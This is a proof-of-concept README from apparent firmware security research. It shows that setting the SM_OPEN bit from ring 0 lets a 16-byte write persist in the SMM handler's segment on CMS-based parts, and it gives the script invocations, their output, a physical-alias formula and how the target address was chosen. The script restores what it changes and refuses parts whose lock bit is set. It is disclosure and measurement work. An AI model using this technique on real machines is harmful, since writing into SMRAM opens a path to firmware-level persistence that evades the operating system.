# A write into the SMM handler's own segment

`SM_RAM_CR` at `00:00.0` offset `0x72` carries the SMRAM window's enable bit, its `SM_OPEN` bit (6) and its `SM_LOCK` bit (4) [[`smram-control.asm`](smram-control.asm)]. It reads `0x0a` on every part held: the window enabled, `SM_OPEN` clear, and the lock that would freeze it clear as well. Setting `SM_OPEN` from ring 0 puts the SMM handler's segment in the guest's address space, and a 16-byte write at `0xaf800` reads back after the aperture is closed and reopened, so the write entered the SMRAM backing store. That write is [a high-severity defect](../../vulnerabilities/README.md#persistent-write-into-the-smm-handlers-segment-high), and [System Management Mode](../../smm/README.md) carries the per-platform measurements.

```sh
$ sudo python poc/smram-sentinel/smram-sentinel
$ sudo python poc/smram-sentinel/smram-sentinel --open
$ sudo python poc/smram-sentinel/smram-sentinel --sentinel c3deadbeefc3deadbeefc3deadbeefc3
$ sudo python poc/smram-sentinel/smram-sentinel --alias auto --sentinel 5aa55aa55aa55aa55aa55aa55aa55aa5
```

With no flag it decodes the register and reads the target address as the part stands. `--open` sets `SM_OPEN`, reads, and puts the register byte back. `--sentinel` writes 16 bytes with the aperture open, reads them back, closes the aperture and reads again, reopens and reads a third time, then restores the bytes it found first and says whether the restore took. On CMS 4.5.2:

```text
SM_RAM_CR 0x0a: window enabled, SM_OPEN 0, SM_LOCK 0
SM_RAM_CR := 0x4a: window enabled, SM_OPEN 1, SM_LOCK 0
  0xaf800, aperture open     ffffffffffffffffffffffffffffffff
  after the write            c3deadbeefc3deadbeefc3deadbeefc3
  aperture closed            ffffffffffffffffffffffffffffffff
    uniform, which this read is whatever SMRAM holds, so it says nothing about where the sentinel went
  reopened                   c3deadbeefc3deadbeefc3deadbeefc3
  the sentinel SURVIVED the aperture closing and reopening
  restored                   ffffffffffffffffffffffffffffffff
SM_RAM_CR back to 0x0a: window enabled, SM_OPEN 0, SM_LOCK 0
```

`0xaf800` reads all-ones on that part until it is written, so the bytes that come back are the ones the write put there and nothing else. On a TM5900 that address sits `0xf800` into the handler's own segment: under the shrink, `0x3e8e8000` opens `eb 37 68 00 a8 68 14 00 cb` — a jump over a table and a far return to `A800:0014` — which puts the entry at SMBASE + `0x8000` with SMBASE at `0xa0000`, and [System Management Mode](../../smm/README.md) carries both parts' readings. A later probe at the same address took `0x5a` sixteen times and `0xff` sixteen times, each reading back, so the location is storage rather than a fixed pattern.

`--alias` reads the carve-out at its physical address instead of through the legacy window. The address is a formula, `boundary + 0xe0000 + (addr - 0xa0000)`, where the boundary is the north bridge's `0x4a` in 64 KiB units — `auto` computes it. Combined with `--sentinel`, known bytes go in at `0xaf800` through the legacy window and come back at the physical address, and the original bytes are put back.

```text
SM_RAM_CR 0x0a: window enabled, SM_OPEN 0, SM_LOCK 0
  0x3e8ef800, aperture closed ffffffffffffffffffffffffffffffff
  0x3e8ef800, aperture open  ffffffffffffffffffffffffffffffff
  0xaf800, after the write   5aa55aa55aa55aa55aa55aa55aa55aa5
  0x3e8ef800, read again     5aa55aa55aa55aa55aa55aa55aa55aa5
  the two AGREE, so the carve-out answers at its physical address with the reservation untouched
  0xaf800 restored           ffffffffffffffffffffffffffffffff
SM_RAM_CR back to 0x0a: window enabled, SM_OPEN 0, SM_LOCK 0
```

A write at either address appears at the other. It is the same offset from the boundary that the TM5700 showed from its boundary, `0x070ef800` against a boundary of `0x07000000`.

**That read needs no reservation change.** `SM_OPEN` alone makes the megabyte below `0x3e900000` answer with the reservation at its shipped `0x0180`, while `0x3e900000` and above stay all-ones. So one bit of one configuration byte reaches part of CMS's reserved range, where [shrinking the reservation](../tom-shrink/README.md) — the [north-bridge row](../../vulnerabilities/README.md#cms-memory-and-smram-exposed-by-shrinking-the-reservation-critical) — reaches the range above it.

## Why that address

The handler's entry code sets its stack top at `0xaeff0` growing down and the state-save map sits at `0xafe00`, so `0xaf000`–`0xafdff` is inside the handler's 32 KiB window and outside its code, its stack and its save area. Those three offsets come from the TM5700's image, and on a TM5900 only the entry's position is measured, so the range the script enforces there rests on the two parts sharing that offset. Every path that writes refuses an address outside that range and prints why: above it the handler rewrites the save map on every entry, and below it sit the stack and the code.

## Running it safely

It refuses to touch a part whose `SM_LOCK` is set, and it restores both the register byte and the 16 bytes it wrote.

## Annotated listings

- [`smram-control.asm`](smram-control.asm): Keeps four bits of a guest write to the SMRAM control registers and clears the window-open bit under one test

[Back to the proofs](../README.md) | [Back to the overview](../../README.md)

## AI disclaimer

LLMs generated this file from project research notes, which is what passes for documentation in this project.
